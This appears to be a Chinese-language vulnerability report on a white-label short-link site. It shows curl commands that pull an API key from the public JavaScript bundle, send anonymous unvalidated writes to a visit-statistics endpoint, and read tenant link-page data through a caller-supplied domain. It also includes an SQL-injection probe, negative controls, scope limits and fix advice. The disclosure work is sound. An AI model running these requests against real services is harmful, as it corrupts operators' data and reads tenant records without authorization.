# iAppLink 白标链接站：x-api-key 是唯一门槛，而它由前端 bundle 明文下发

目标形态：`link.<主域>`（短链/白标链接站），外部 API 前缀 `/external-api/`，后端为 AWS ELB + 服务端签名（403 时带 `x-amzn-errortype: ForbiddenException`）。

## 0. 前置

- 零账号 / 零 Cookie / 零 Authorization
- `curl --noproxy '*'` 直连（走平台代理会被改写或拿不到真实回显）
- 想排除单节点异常时用 `--resolve` 交叉打两个 ELB 节点

## 1. 从公开前端包取 x-api-key

```bash
H='https://link.<主域>'
curl -sk --noproxy '*' "$H/" -o idx.html
P=$(grep -oE '/main\.[A-Za-z0-9._-]+\.js' idx.html | head -1)
curl -sk --noproxy '*' "$H$P" -o main.js
grep -o 'API_KEY:"[^"]*"' main.js     # → API_KEY:"<REDACTED>"
# 同文件常同时给出 apiURL / externalApiURL / SERVER_PORT
```

key 随构建轮换，**每次都要现取**，不要写死旧值。

## 2. 统计写入：零认证、零字段校验

```bash
curl -sk --noproxy '*' -D - \
  -H "x-api-key: <KEY>" -H 'Content-Type: application/json' \
  -X POST --data '{}' "$H/external-api/visit"
```

命中：`HTTP/2 200`，body `{"message_id":"<uuid>"}`。
- 连续 3 次请求返回 3 个不同 message_id ⇒ 逐请求真实落库，不是缓存回放。
- 换成富字段 body（slug/domain/user_agent/link_visit/client/os）同样 200 + 新 message_id ⇒ 服务端也不做 schema 校验。

## 3. 阴性对照（证明 key 就是唯一门槛）

同请求去掉 `x-api-key`：

```
HTTP/2 403  {"message":"Forbidden"}   x-amzn-errortype: ForbiddenException
```

再补一发「带 key 打未开通路由」：`/external-api/auth/email` → 403 `{"message":"Missing Authentication Token"}`，用于区分「路由不存在」与「key 被拒」。

## 4. 数据面：同一公开 key 读白标租户链接页

```bash
curl -sk --noproxy '*' -H "x-api-key: <KEY>" -H 'Content-Type: application/json' \
  "$H/external-api/link?urm_id=cccccccc-cccc-4ccc-8ccc-cccccccccccc&urm_slug=test&urm_domain=<租户域>"
```

命中：`200` + `{"og":{"site_name":...},"links":[{"name":"WEB","url":...}],"urm_id":"..."}`。

关键点：
- `urm_domain` 完全由调用方指定，服务端据此取租户记录；
- `urm_id` 只回显不参与校验（传 `not-a-uuid` 仍 200 返回完整租户数据）；
- 换成不存在的域名/slug 会落到硬编码兜底（极小 body），可用以判断是否命中真实租户。

## 5. 判据与边界

成立：匿名公网用户可凭一处公开字符串无限制写入访问记录（统计污染 / 数据完整性破坏），并可读白标租户的链接页配置。

未证实（不要夸大成数据泄露/接管）：
- 未取到主站自身真实短链数据（换 `urm_slug`/`urm_domain` 回落硬编码兜底）；
- 未发现开放重定向（跳转目标来自服务端存储字段，请求参数改不动）；
- 无 preview/parse 类接口，不存在 SSRF；slug 注入 `and 1=1` 与 `1=2` 返回同长，无 SQLi 真假分叉。

## 6. 修复建议

- 该 key 不应作为鉴权：外部写接口需绑定用户/租户级凭证 + 来源校验（Origin/Referer、CAPTCHA、设备指纹）；
- 对 `visit` 加字段 schema 校验与速率限制；
- `link` 的租户归属必须由服务端会话/签名决定，不接受调用方传 `urm_domain` 直接取数。